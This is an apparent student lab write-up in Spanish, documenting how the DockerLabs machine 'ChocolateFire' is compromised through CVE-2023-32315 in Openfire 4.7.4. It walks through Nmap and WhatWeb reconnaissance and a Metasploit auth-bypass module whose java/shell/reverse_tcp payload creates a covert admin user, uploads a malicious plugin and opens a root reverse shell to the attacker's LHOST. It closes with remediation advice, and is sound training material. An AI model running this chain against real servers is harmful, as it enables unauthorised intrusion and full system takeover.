<div align="center">

# 🔥 Reporte de Actividad

### Explotación de la máquina **ChocolateFire**

*Plataforma DockerLabs — Análisis de vulnerabilidad en Openfire 4.7.4 (CVE-2023-32315)*

<img src="../images/chocolatefire-fig01.png" width="480" alt="Ficha de la máquina ChocolateFire en DockerLabs"/>

*Figura 1. Ficha de la máquina "ChocolateFire" en la plataforma DockerLabs.*

</div>

<br>

| Campo | Detalle |
|---|---|
| **Máquina** | ChocolateFire |
| **Plataforma** | DockerLabs |
| **Dificultad** | Medio |
| **Autor** | El Pingüino de Mario |
| **Sistema objetivo** | `172.17.0.2` (Openfire 4.7.4) |
| **Vulnerabilidad explotada** | CVE-2023-32315 — Path Traversal / Auth Bypass con RCE |
| **Herramientas usadas** | Nmap, WhatWeb, Navegador web, Metasploit Framework |

---

## 📑 Tabla de contenido

1. [Introducción y objetivo](#1-introducción-y-objetivo)
2. [Despliegue del laboratorio](#2-despliegue-del-laboratorio)
3. [Reconocimiento: escaneo de puertos con Nmap](#3-reconocimiento-escaneo-de-puertos-con-nmap)
4. [Identificación de la aplicación web y su versión](#4-identificación-de-la-aplicación-web-y-su-versión)
5. [Enumeración con WhatWeb](#5-enumeración-con-whatweb)
6. [Búsqueda de la vulnerabilidad](#6-búsqueda-de-la-vulnerabilidad)
7. [Explotación con Metasploit Framework](#7-explotación-con-metasploit-framework)
8. [Verificación del acceso obtenido](#8-verificación-del-acceso-obtenido)
9. [Conclusiones](#9-conclusiones)

---

## 1. Introducción y objetivo

El presente reporte documenta, de forma detallada y profesional, el proceso completo de despliegue, reconocimiento, enumeración y explotación de la máquina vulnerable **"ChocolateFire"**, obtenida desde la plataforma DockerLabs. El objetivo de la práctica es aplicar una metodología de pentesting ordenada —reconocimiento, identificación de servicios, búsqueda de vulnerabilidades y explotación— sobre un servicio Openfire desactualizado, hasta conseguir una shell con privilegios dentro del sistema objetivo.

A lo largo del documento se explica el propósito de cada comando ejecutado, se interpreta la salida mostrada en cada captura de pantalla y se justifica la decisión tomada en cada fase, de manera que el reporte sirva tanto como evidencia de la actividad como material de estudio.

### 1.1 Metodología

- Despliegue del entorno vulnerable en un contenedor Docker.
- Escaneo de puertos y servicios con Nmap.
- Identificación de la aplicación web y su versión (manual y con WhatWeb).
- Investigación de vulnerabilidades públicas asociadas a la versión detectada.
- Explotación mediante un módulo de Metasploit Framework.
- Verificación del acceso obtenido en el sistema comprometido.

---

## 2. Despliegue del laboratorio

El primer paso consiste en descargar el laboratorio "ChocolateFire" desde DockerLabs y transferirlo a la máquina atacante, en este caso Kali Linux. Una vez descargado, se descomprime el paquete y se abre una terminal en la ruta donde quedaron los archivos.

<div align="center">
<img src="../images/chocolatefire-fig02.png" width="420" alt="Acceso a la carpeta del laboratorio y ejecución del script de despliegue"/>

*Figura 2. Acceso a la carpeta del laboratorio y ejecución del script de despliegue.*
</div>

### 2.1 Explicación de los comandos

```bash
cd docker
ls
sudo bash auto_deploy.sh chocolatefire.tar
```

- **`cd docker`** — cambia el directorio de trabajo hacia la carpeta "docker", ubicada en el Escritorio, donde se encuentran los ficheros del laboratorio.
- **`ls`** — lista el contenido de la carpeta actual; permite confirmar que están presentes el script `auto_deploy.sh` y los archivos `chocolatefire.tar` y `chocolatefire.zip`.
- **`sudo bash auto_deploy.sh chocolatefire.tar`** — ejecuta con privilegios de superusuario el script de despliegue automático, pasando como argumento el archivo `.tar` de la máquina. Este script se encarga de crear y levantar el contenedor Docker con el servicio Openfire vulnerable, dejándolo accesible en la red interna (`172.17.0.2`) para su posterior análisis.

---

## 3. Reconocimiento: escaneo de puertos con Nmap

Con la máquina ya desplegada y en ejecución, se procede a identificar qué puertos y servicios se encuentran abiertos en la dirección IP del objetivo (`172.17.0.2`), paso fundamental para orientar el resto del análisis.

<div align="center">
<img src="../images/chocolatefire-fig03.png" width="420" alt="Escaneo de puertos y servicios con Nmap"/>

*Figura 3. Escaneo de puertos y servicios con Nmap sobre 172.17.0.2.*
</div>

### 3.1 Explicación del comando

```bash
sudo nmap -p- -sS -sC -sV -T5 -n -Pn -vvv 172.17.0.2
```

- **`sudo`** — ejecuta nmap con permisos de administrador, necesarios para algunos tipos de escaneo a bajo nivel como el SYN scan.
- **`-p-`** — indica a Nmap que escanee la totalidad de los 65535 puertos, en lugar de limitarse a los más comunes.
- **`-sS`** — realiza un escaneo SYN Stealth ("escaneo sigiloso"), que envía paquetes SYN sin completar el handshake TCP, siendo más rápido y discreto.
- **`-sC`** — ejecuta los scripts por defecto del Nmap Scripting Engine (NSE) para obtener información adicional de los servicios detectados.
- **`-sV`** — intenta determinar la versión exacta del servicio y del software que corre detrás de cada puerto abierto.
- **`-T5`** — fija la plantilla de temporización más agresiva (*Insane*), priorizando la velocidad del escaneo.
- **`-n`** — desactiva la resolución de DNS, para no perder tiempo intentando resolver nombres de dominio.
- **`-Pn`** — omite el descubrimiento de host mediante ping (asume que el host está activo), útil cuando el equipo filtra las solicitudes ICMP.
- **`-vvv`** — activa el modo "muy verboso", mostrando en tiempo real cada puerto que se va descubriendo.

Como se observa en la Figura 3, el escaneo revela varios puertos abiertos en el objetivo: `22/tcp` (SSH), y un conjunto de puertos característicos de Openfire — `5222`, `5223`, `5262`, `5263`, `5269`, `5270`, `5275`, `5276` (usados para XMPP y conexiones de servidor a servidor), además de `7070/tcp`, `7777/tcp` y `9090/tcp`, que resultan clave para el resto de la intrusión.

<div align="center">
<img src="../images/chocolatefire-fig04.png" width="560" alt="Detalle de los servicios identificados en los puertos 7070, 7777 y 9090"/>

*Figura 4. Detalle de los servicios identificados en los puertos 7070, 7777 y 9090.*
</div>

La ampliación de resultados del propio Nmap (apoyada en los scripts `-sC`/`-sV`) permite interpretar cada puerto:

- **`7070/tcp` (http, Jetty)** — identificado como "Openfire HTTP Binding Service"; es la interfaz web de administración de Openfire, servida por el contenedor web Jetty.
- **`7777/tcp` (socks5)** — expone un proxy SOCKS5 sin autenticación, aunque la propia herramienta indica que la conexión no está permitida por el conjunto de reglas (*ruleset*).
- **`9090/tcp`** — aunque Nmap lo etiqueta erróneamente como "Apache Hadoop datanode" por similitud de huellas (*fingerprint*), las cabeceras HTTP (`jive-ibtn`, `jive-btn-gradient`) y el resto de la práctica confirman que en realidad se trata del panel de administración web de Openfire, motivo por el cual más adelante se accede a él mediante el navegador.

---

## 4. Identificación de la aplicación web y su versión

Antes de buscar un exploit es indispensable confirmar con precisión qué aplicación y qué versión se está ejecutando en el servicio web detectado. Se accede por tanto desde el navegador a la dirección IP del contenedor en el puerto correspondiente al panel de Openfire.

<div align="center">
<img src="../images/chocolatefire-fig05.png" width="260" alt="Consola de administración de Openfire con la versión visible"/>

*Figura 5. Consola de administración de Openfire, con la versión visible en la parte inferior del formulario de acceso.*
</div>

En este caso la propia página de login expone directamente el dato: **"Openfire, Version: 4.7.4"**, visible al pie del formulario, lo que evita tener que buscar la versión por otros medios.

El documento señala además el procedimiento alternativo a seguir cuando la versión no se muestra de forma visible en la interfaz: inspeccionar el código fuente de la página con clic derecho → **"Ver código fuente de la página"** (*view page source*) y, apoyándose en el buscador del navegador (`Ctrl + F`), localizar la palabra **"version"** dentro del HTML.

<div align="center">
<img src="../images/chocolatefire-fig06.png" width="480" alt="Código fuente de la página de login con la versión resaltada"/>

*Figura 6. Código fuente de la página de login; se resalta el campo que contiene la versión de Openfire.*
</div>

Como se aprecia en la Figura 6, dentro del HTML existe un elemento `<div class="text" id="jive-loginVersion">` que contiene literalmente el texto **"Openfire, Version: 4.7.4</div>"**, confirmando por una segunda vía la versión exacta del servicio.

---

## 5. Enumeración con WhatWeb

Kali Linux incorpora la herramienta **WhatWeb**, orientada a identificar tecnologías, frameworks y aplicaciones que corren detrás de un servidor web a partir de sus cabeceras, cookies y contenido. Se emplea como verificación cruzada de lo observado manualmente.

```bash
whatweb 172.17.0.2:9090
```

- **`whatweb`** — invoca la herramienta de *fingerprinting* web.
- **`172.17.0.2:9090`** — indica la dirección IP y el puerto del objetivo a analizar; en un entorno real este dato se sustituye por la IP o URL correspondiente (`whatweb <ip o url>`).

<div align="center">
<img src="../images/chocolatefire-fig07.png" width="620" alt="Resultado de WhatWeb contra el puerto 9090"/>

*Figura 7. Resultado de WhatWeb contra el puerto 9090 del objetivo.*
</div>

La salida de WhatWeb confirma varios hallazgos relevantes: existe una redirección (`302`) desde la raíz hacia `/index.jsp` y de ahí hacia `/login.jsp`, se identifican cookies de sesión (`JSESSIONID`) y de protección CSRF (`csrf`), el uso de tecnología Java, un campo de contraseña (`PasswordField`), y de forma explícita el título de la página: **"Openfire Admin Console"**, ratificando que el servicio corresponde a la consola de administración de Openfire.

---

## 6. Búsqueda de la vulnerabilidad

Con la versión exacta confirmada (Openfire 4.7.4), se procede a investigar si existen vulnerabilidades públicas conocidas y explotables para esa versión, de forma análoga al procedimiento seguido en una práctica anterior.

<div align="center">
<img src="../images/chocolatefire-fig08.png" width="520" alt="Búsqueda en Google de Openfire Version 4.7.4 exploit"/>

*Figura 8. Búsqueda en Google de "Openfire, Version: 4.7.4 exploit".*
</div>

La búsqueda remite de inmediato al identificador **CVE-2023-32315**, documentado por INCIBE y por el catálogo KEV de CISA (vulnerabilidades explotadas activamente). Según la información recabada, Openfire 4.7.4 es vulnerable a una falla crítica de evasión de autenticación mediante *path traversal* en su consola de administración, la cual permite la ejecución remota de código (RCE). El fallo reside en el filtro de autenticación de la consola administrativa (`AuthCheckFilter.java`), que no decodifica correctamente determinadas secuencias de caracteres en la URL, permitiendo a un atacante no autenticado acceder a rutas protegidas del panel de administración.

> **CVE-2023-32315** · Auth Bypass + Path Traversal → RCE · Rank: *excellent*

---

## 7. Explotación con Metasploit Framework

Identificado el CVE correspondiente, se utiliza **Metasploit Framework** (`msfconsole`) para automatizar la explotación de la vulnerabilidad, de la misma manera en que se procedió en la práctica previa.

### 7.1 Búsqueda del módulo

```bash
msf > search CVE-2023-32315
```

El comando `search CVE-2023-32315` consulta la base de datos interna de Metasploit por módulos relacionados con dicho identificador de vulnerabilidad.

<div align="center">
<img src="../images/chocolatefire-fig09.png" width="560" alt="Resultado de la búsqueda del módulo en Metasploit"/>

*Figura 9. Resultado de la búsqueda; módulo exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315.*
</div>

El resultado localiza el módulo `exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315`, calificado con un ranking **"excellent"** (alta fiabilidad y bajo riesgo de dejar el servicio inestable) y con comprobación automática disponible (`Check: Yes`). A continuación, tal como indica la propia consola, se selecciona el módulo con `use 0` o con su nombre completo (`use exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315`).

### 7.2 Configuración del módulo

Una vez dentro del contexto del exploit, se revisan y configuran sus opciones antes de lanzarlo.

```bash
msf exploit(...) > show options
msf exploit(...) > set LHOST 192.168.1.75
msf exploit(...) > set RHOSTS 172.17.0.2
msf exploit(...) > run
```

- **`show options`** — muestra todos los parámetros configurables del módulo seleccionado: datos del exploit (`RHOSTS`, `RPORT`, `TARGETURI`, `SSL`, `VHOST`) y del payload asociado (`LHOST`, `LPORT`).
- **`set LHOST 192.168.1.75`** — define la dirección IP de la máquina atacante (*Local Host*), es decir, a dónde debe conectarse de vuelta la shell reversa una vez comprometido el objetivo.
- **`set RHOSTS 172.17.0.2`** — define la dirección IP de la máquina víctima (*Remote Host*), el contenedor donde corre Openfire 4.7.4.
- **`run`** — lanza la ejecución del exploit con la configuración indicada.

<div align="center">
<img src="../images/chocolatefire-fig11.png" width="560" alt="Salida de show options con los parámetros del exploit"/>

*Figura 11. Salida de "show options": parámetros del exploit y del payload java/shell/reverse_tcp.*
</div>

En la Figura 11 se aprecia que el payload asociado por defecto es `java/shell/reverse_tcp`, coherente con que Openfire es una aplicación basada en Java; el puerto remoto (`RPORT`) queda fijado en `9090`, que es justamente el puerto identificado anteriormente como la consola de administración, y el objetivo de explotación (*Exploit target*) es **"Java Universal"**.

<div align="center">
<img src="../images/chocolatefire-fig10.png" width="480" alt="Asignación de LHOST y RHOSTS antes de ejecutar el exploit"/>

*Figura 10. Asignación de LHOST y RHOSTS antes de ejecutar el exploit.*
</div>

### 7.3 Ejecución del exploit

<div align="center">
<img src="../images/chocolatefire-fig12.png" width="560" alt="Ejecución del exploit y obtención de una shell como root"/>

*Figura 12. Ejecución del exploit y obtención de una shell como root en el sistema objetivo.*
</div>

Al ejecutar `run`, el módulo realiza automáticamente toda la cadena de ataque, cuyo registro conviene interpretar paso a paso:

- **`Started reverse TCP handler on 192.168.1.75:4444`** — Metasploit levanta un *listener* en la máquina atacante, a la espera de la conexión de vuelta del payload.
- **`Running automatic check... The target appears to be vulnerable. Openfire version is 4.7.4`** — el módulo verifica por sí mismo que el objetivo es explotable antes de continuar.
- **`Grabbing the cookies / JSESSIONID=... / csrf=...`** — el exploit obtiene una cookie de sesión y un token CSRF válidos abusando del fallo de *path traversal*, sin necesidad de credenciales legítimas.
- **`Adding a new admin user`** — aprovechando el *bypass* de autenticación, el módulo crea de forma encubierta un nuevo usuario administrador (`kxhkwvxg`) con una contraseña aleatoria, para disponer de acceso privilegiado dentro del panel.
- **`Logging in with admin user... Upload and execute plugin ... with payload java/shell/reverse_tcp`** — con el usuario recién creado, el exploit sube un plugin malicioso a Openfire (funcionalidad legítima que normalmente usan los administradores para extender el servidor) y lo ejecuta, incrustando en él el payload.
- **`Sending stage (2952 bytes) to 172.17.0.2`** — se transmite la segunda etapa del payload (el *"stage"*) al objetivo ya comprometido.
- **`Plugin ... / Admin user ... need manually clean-up via Openfire Admin console`** — Metasploit advierte honestamente que el plugin y el usuario administrador creados son artefactos de la explotación y deberían eliminarse manualmente desde la consola tras finalizar la prueba, como buena práctica de limpieza (*clean-up*).
- **`Command shell session 2 opened (192.168.1.75:4444 → 172.17.0.2:40790)`** — se establece con éxito la sesión de shell reversa entre atacante y víctima.

---

## 8. Verificación del acceso obtenido

Una vez abierta la shell, se ejecutan un par de comandos básicos para confirmar el nivel de acceso logrado dentro del sistema comprometido:

```bash
ls
whoami
```

- **`ls`** — lista el contenido del directorio de trabajo dentro del contenedor víctima, mostrando carpetas y scripts propios de la instalación de Openfire: `extra`, `openfire`, `openfire.sh`, `openfirectl`.
- **`whoami`** — muestra el usuario bajo el cual se está ejecutando la shell obtenida.

El resultado del comando `whoami` devuelve **`root`**, lo que confirma que la explotación no solo permitió ejecutar código de forma remota, sino que además el servicio Openfire del contenedor corría con el máximo nivel de privilegios, logrando así un **compromiso total** (*full compromise*) de la máquina ChocolateFire.

---

## 9. Conclusiones

La máquina ChocolateFire permitió poner en práctica una metodología de pentesting completa: desde el despliegue del entorno, pasando por el reconocimiento de puertos y servicios con Nmap, la identificación precisa de la versión de la aplicación web (tanto de forma manual como con WhatWeb), hasta la investigación y explotación de una vulnerabilidad crítica real (**CVE-2023-32315**) documentada y catalogada como explotada activamente.

El hallazgo principal es que una consola de administración expuesta y desactualizada (Openfire 4.7.4) puede derivar en una ejecución remota de código y en el compromiso total del sistema con privilegios de `root`, a través de un fallo de evasión de autenticación por *path traversal*. Como recomendación de remediación, se sugiere:

- ✅ Actualizar Openfire a una versión parcheada.
- ✅ Restringir el acceso a la consola de administración únicamente a redes de confianza.
- ✅ Aplicar monitoreo sobre la creación de usuarios administradores y la instalación de plugins.

<div align="center">

---
*Reporte elaborado como evidencia de la práctica sobre la máquina ChocolateFire — DockerLabs.*

</div>
